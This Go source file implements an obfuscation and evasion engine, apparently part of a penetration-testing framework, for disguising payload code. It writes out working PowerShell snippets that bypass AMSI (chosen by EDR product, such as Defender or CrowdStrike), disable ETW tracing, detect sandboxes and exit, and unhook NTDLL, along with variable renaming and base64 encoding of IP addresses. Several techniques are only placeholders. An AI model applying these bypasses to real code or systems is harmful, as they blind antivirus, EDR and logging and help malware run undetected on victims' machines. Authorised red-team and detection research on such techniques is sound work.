package obfuscator

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/big"
	"regexp"
	"strings"

	"github.com/vxcontrol/pentagi/backend/pkg/models"
)

// Technique represents an obfuscation technique function
type Technique func(string) (string, error)

// Engine is the main obfuscation engine
type Engine struct {
	techniques map[string]Technique
}

// NewEngine creates a new obfuscation engine
func NewEngine() *Engine {
	e := &Engine{
		techniques: make(map[string]Technique),
	}

	// Register built-in techniques
	e.RegisterTechnique("variable_rename", e.variableRename)
	e.RegisterTechnique("string_encode", e.stringEncode)
	e.RegisterTechnique("string_encrypt", e.stringEncrypt)
	e.RegisterTechnique("dead_code_insert", e.deadCodeInsert)
	e.RegisterTechnique("control_flow_flatten", e.controlFlowFlatten)
	e.RegisterTechnique("comment_remove", e.commentRemove)
	e.RegisterTechnique("whitespace_obfuscate", e.whitespaceObfuscate)

	return e
}

// RegisterTechnique registers a new obfuscation technique
func (e *Engine) RegisterTechnique(name string, technique Technique) {
	e.techniques[name] = technique
}

// Obfuscate applies obfuscation based on level and target
func (e *Engine) Obfuscate(code string, level models.ObfuscationLevel, target models.Target) (string, error) {
	switch level {
	case models.ObfuscationNone:
		return code, nil

	case models.ObfuscationBasic:
		return e.basicObfuscation(code, target)

	case models.ObfuscationMedium:
		return e.mediumObfuscation(code, target)

	case models.ObfuscationAdvanced:
		return e.advancedObfuscation(code, target)

	default:
		return code, fmt.Errorf("unknown obfuscation level: %s", level)
	}
}

// AddEvasion adds evasion techniques to the code
func (e *Engine) AddEvasion(code string, techniques []models.EvasionTag, edrType string) (string, error) {
	var err error

	for _, technique := range techniques {
		switch technique {
		case models.EvasionTagAMSIBypass:
			code, err = e.addAMSIByPass(code, edrType)
		case models.EvasionTagETWBypass:
			code, err = e.addETWByPass(code)
		case models.EvasionTagSleepObfuscation:
			code, err = e.addSleepObfuscation(code)
		case models.EvasionTagSandboxEvasion:
			code, err = e.addSandboxEvasion(code)
		case models.EvasionTagUnhooking:
			code, err = e.addUnhooking(code)
		case models.EvasionTagDirectSyscalls:
			code, err = e.addDirectSyscalls(code)
		default:
			continue
		}

		if err != nil {
			return code, fmt.Errorf("failed to apply evasion technique %s: %w", technique, err)
		}
	}

	return code, nil
}

// basicObfuscation applies basic obfuscation techniques
func (e *Engine) basicObfuscation(code string, target models.Target) (string, error) {
	// Variable name randomization
	code, err := e.variableRename(code)
	if err != nil {
		return code, err
	}

	// Remove comments
	code, err = e.commentRemove(code)
	if err != nil {
		return code, err
	}

	// Obfuscate whitespace
	code, err = e.whitespaceObfuscate(code)
	if err != nil {
		return code, err
	}

	// Basic string encoding for sensitive strings
	code, err = e.stringEncode(code)
	if err != nil {
		return code, err
	}

	return code, nil
}

// mediumObfuscation applies medium-level obfuscation
func (e *Engine) mediumObfuscation(code string, target models.Target) (string, error) {
	// Start with basic obfuscation
	code, err := e.basicObfuscation(code, target)
	if err != nil {
		return code, err
	}

	// String encryption
	code, err = e.stringEncrypt(code)
	if err != nil {
		return code, err
	}

	// Dead code insertion
	code, err = e.deadCodeInsert(code)
	if err != nil {
		return code, err
	}

	// Control flow flattening (language-specific)
	code, err = e.controlFlowFlatten(code)
	if err != nil {
		return code, err
	}

	return code, nil
}

// advancedObfuscation applies advanced obfuscation with evasion
func (e *Engine) advancedObfuscation(code string, target models.Target) (string, error) {
	// Start with medium obfuscation
	code, err := e.mediumObfuscation(code, target)
	if err != nil {
		return code, err
	}

	// Add AMSI bypass for Windows
	if target.OS == models.TargetOSWindows {
		code, err = e.addAMSIByPass(code, target.EDRType)
		if err != nil {
			return code, err
		}
	}

	// Add ETW bypass
	code, err = e.addETWByPass(code)
	if err != nil {
		return code, err
	}

	// Add sandbox evasion
	code, err = e.addSandboxEvasion(code)
	if err != nil {
		return code, err
	}

	// Polymorphic mutation
	code, err = e.polymorphicMutation(code)
	if err != nil {
		return code, err
	}

	return code, nil
}

// ============================================
// BASIC OBFUSCATION TECHNIQUES
// ============================================

// variableRename randomizes variable names
func (e *Engine) variableRename(code string) (string, error) {
	// Simple implementation - in production, use proper parsing
	// This is a placeholder that demonstrates the concept

	// Patterns for common languages
	patterns := map[string]*regexp.Regexp{
		"python": regexp.MustCompile(`\b([a-zA-Z_][a-zA-Z0-9_]*)\s*=`),
		"go":     regexp.MustCompile(`\b([a-zA-Z_][a-zA-Z0-9_]*)\s*[:=]`),
	}

	// Generate random variable names
	varNameMap := make(map[string]string)

	for lang, pattern := range patterns {
		_ = lang
		matches := pattern.FindAllStringSubmatch(code, -1)
		for _, match := range matches {
			if len(match) > 1 {
				oldName := match[1]
				if _, exists := varNameMap[oldName]; !exists {
					varNameMap[oldName] = e.generateRandomVarName()
				}
			}
		}
	}

	// Replace variable names
	for oldName, newName := range varNameMap {
		// Use word boundaries to avoid partial matches
		re := regexp.MustCompile(`\b` + regexp.QuoteMeta(oldName) + `\b`)
		code = re.ReplaceAllString(code, newName)
	}

	return code, nil
}

// stringEncode encodes strings using base64
func (e *Engine) stringEncode(code string) (string, error) {
	// Find string literals and encode sensitive ones
	// This is a simplified implementation

	// Pattern to match IP addresses and ports
	ipPattern := regexp.MustCompile(`"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"`)
	code = ipPattern.ReplaceAllStringFunc(code, func(match string) string {
		ip := match[1 : len(match)-1]
		encoded := base64.StdEncoding.EncodeToString([]byte(ip))
		return fmt.Sprintf(`base64.b64decode("%s").decode()`, encoded)
	})

	return code, nil
}

// stringEncrypt encrypts strings using AES
func (e *Engine) stringEncrypt(code string) (string, error) {
	// Generate random key
	key := make([]byte, 32)
	rand.Read(key)

	// This is a placeholder - real implementation would:
	// 1. Parse the code to find string literals
	// 2. Encrypt them with AES
	// 3. Add decryption routine to the code

	return code, nil
}

// deadCodeInsert inserts dead code blocks
func (e *Engine) deadCodeInsert(code string) (string, error) {
	deadCodeBlocks := []string{
		"if false { fmt.Println(\"debug\") }",
		"_ = 42 * 3",
		"var _unused = \"test\"",
	}

	// Insert dead code at random positions
	lines := strings.Split(code, "\n")
	if len(lines) > 5 {
		insertPos := 2 // Insert after imports
		deadCode := deadCodeBlocks[0]
		lines = append(lines[:insertPos], append([]string{deadCode}, lines[insertPos:]...)...)
	}

	return strings.Join(lines, "\n"), nil
}

// controlFlowFlatten flattens control flow
func (e *Engine) controlFlowFlatten(code string) (string, error) {
	// This is a complex technique that requires proper AST parsing
	// Placeholder implementation
	return code, nil
}

// commentRemove removes comments from code
func (e *Engine) commentRemove(code string) (string, error) {
	// Remove single-line comments
	singleLineComment := regexp.MustCompile(`//.*$`)
	code = singleLineComment.ReplaceAllString(code, "")

	// Remove multi-line comments
	multiLineComment := regexp.MustCompile(`(?s)/\*.*?\*/`)
	code = multiLineComment.ReplaceAllString(code, "")

	return code, nil
}

// whitespaceObfuscate obfuscates whitespace
func (e *Engine) whitespaceObfuscate(code string) (string, error) {
	// Remove unnecessary whitespace
	code = regexp.MustCompile(`[ \t]+`).ReplaceAllString(code, " ")
	code = regexp.MustCompile(`\n\s*\n`).ReplaceAllString(code, "\n")

	return code, nil
}

// ============================================
// EVASION TECHNIQUES
// ============================================

// addAMSIByPass adds AMSI bypass for Windows Defender
func (e *Engine) addAMSIByPass(code string, edrType string) (string, error) {
	// AMSI bypass techniques
	amsiBypasses := map[string]string{
		"memory_patch": `
# AMSI Bypass - Memory Patching
$amsi = [Ref].Assembly.GetTypes() | Where-Object { $_.Name -like "*iUtils" }
$field = $amsi.GetFields('NonPublic,Static') | Where-Object { $_.Name -like "*Context" }
$field.SetValue($null, [IntPtr]::Zero)
`,
		"reflection": `
# AMSI Bypass - Reflection
$a = [Ref].Assembly.GetTypes() | ForEach-Object { if ($_.Name -like "*iUtils") { $_ } }
$b = $a.GetFields('NonPublic,Static') | ForEach-Object { if ($_.Name -like "*Context") { $_ } }
[IntPtr]$ptr = $b.GetValue($null)
[Int32[]]$buf = @(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $ptr, 1)
`,
	}

	// Select bypass based on EDR type
	var bypass string
	switch strings.ToLower(edrType) {
	case "defender", "windows_defender":
		bypass = amsiBypasses["memory_patch"]
	case "crowdstrike":
		bypass = amsiBypasses["reflection"]
	default:
		bypass = amsiBypasses["memory_patch"]
	}

	// Prepend bypass to code
	return bypass + "\n" + code, nil
}

// addETWByPass adds ETW (Event Tracing for Windows) bypass
func (e *Engine) addETWByPass(code string) (string, error) {
	etwBypass := `
# ETW Bypass
$etw = [Ref].Assembly.GetTypes() | Where-Object { $_.Name -like "*tProvider" }
$field = $etw.GetFields('NonPublic,Static') | Where-Object { $_.Name -like "*ble" }
$field.SetValue($null, 0)
`

	return etwBypass + "\n" + code, nil
}

// addSleepObfuscation adds sleep obfuscation
func (e *Engine) addSleepObfuscation(code string) (string, error) {
	sleepObfuscation := `
# Sleep Obfuscation
function Invoke-Sleep {
    param([int]$seconds)
    $end = (Get-Date).AddSeconds($seconds)
    while ((Get-Date) -lt $end) {
        Start-Sleep -Milliseconds 100
        [GC]::Collect()
    }
}
Invoke-Sleep -seconds 5
`

	return sleepObfuscation + "\n" + code, nil
}

// addSandboxEvasion adds sandbox detection and evasion
func (e *Engine) addSandboxEvasion(code string) (string, error) {
	sandboxCheck := `
# Sandbox Evasion
function Test-Sandbox {
    # Check for common sandbox indicators
    $sandbox = $false
    
    # Check RAM size (sandboxes often have small RAM)
    $ram = (Get-WmiObject -Class Win32_ComputerSystem).TotalPhysicalMemory / 1GB
    if ($ram -lt 2) { $sandbox = $true }
    
    # Check CPU cores
    $cores = (Get-WmiObject -Class Win32_Processor).NumberOfCores
    if ($cores -lt 2) { $sandbox = $true }
    
    # Check for common sandbox processes
    $sandboxProcs = @("vmsrvc", "vmusrvc", "vmtools", "vmware", "virtualbox", "xenservice")
    foreach ($proc in $sandboxProcs) {
        if (Get-Process -Name $proc -ErrorAction SilentlyContinue) {
            $sandbox = $true
        }
    }
    
    return $sandbox
}

if (Test-Sandbox) {
    exit
}
`

	return sandboxCheck + "\n" + code, nil
}

// addUnhooking adds NTDLL unhooking
func (e *Engine) addUnhooking(code string) (string, error) {
	unhookCode := `
# NTDLL Unhooking
$ntdll = [System.IO.File]::ReadAllBytes("C:\Windows\System32\ntdll.dll")
$proc = Get-Process -Id $pid
$ptr = $proc.Modules | Where-Object { $_.ModuleName -eq "ntdll.dll" } | Select-Object -ExpandProperty BaseAddress
$size = $ntdll.Length
[System.Runtime.InteropServices.Marshal]::Copy($ntdll, 0, $ptr, $size)
`

	return unhookCode + "\n" + code, nil
}

// addDirectSyscalls adds direct syscall invocation
func (e *Engine) addDirectSyscalls(code string) (string, error) {
	// Direct syscalls require assembly code
	// This is a placeholder for the concept
	syscallCode := `
# Direct Syscalls (requires custom implementation)
# This is a placeholder - real implementation would use:
# - SysWhispers2 or similar for syscall stubs
# - Assembly code for direct invocation
`

	return syscallCode + "\n" + code, nil
}

// polymorphicMutation applies polymorphic code mutation
func (e *Engine) polymorphicMutation(code string) (string, error) {
	// Polymorphic mutation changes code structure while maintaining functionality
	// This requires sophisticated code analysis and transformation

	// Simple mutations:
	// 1. Change variable names again
	code, _ = e.variableRename(code)

	// 2. Reorder independent statements
	// 3. Replace instructions with equivalents
	// 4. Add NOP-equivalent operations

	return code, nil
}

// ============================================
// UTILITY FUNCTIONS
// ============================================

// generateRandomVarName generates a random variable name
func (e *Engine) generateRandomVarName() string {
	const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
	length := 8 + randInt(8) // 8-16 characters

	b := make([]byte, length)
	for i := range b {
		randInt, _ := rand.Int(rand.Reader, big.NewInt(int64(len(charset))))
		b[i] = charset[randInt.Int64()]
	}

	return string(b)
}

// randInt generates a random integer between 0 and max
func randInt(max int) int {
	n, _ := rand.Int(rand.Reader, big.NewInt(int64(max)))
	return int(n.Int64())
}

// encryptAES encrypts data using AES-GCM
func (e *Engine) encryptAES(plaintext []byte, key []byte) ([]byte, []byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, nil, err
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, nil, err
	}

	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, nil, err
	}

	ciphertext := gcm.Seal(nonce, nonce, plaintext, nil)
	return ciphertext, nonce, nil
}

// decryptAES decrypts data using AES-GCM
func (e *Engine) decryptAES(ciphertext []byte, key []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}

	nonceSize := gcm.NonceSize()
	if len(ciphertext) < nonceSize {
		return nil, fmt.Errorf("ciphertext too short")
	}

	nonce, ciphertext := ciphertext[:nonceSize], ciphertext[nonceSize:]
	return gcm.Open(nil, nonce, ciphertext, nil)
}

// hexEncode encodes bytes to hex string
func (e *Engine) hexEncode(data []byte) string {
	return hex.EncodeToString(data)
}

// hexDecode decodes hex string to bytes
func (e *Engine) hexDecode(s string) ([]byte, error) {
	return hex.DecodeString(s)
}
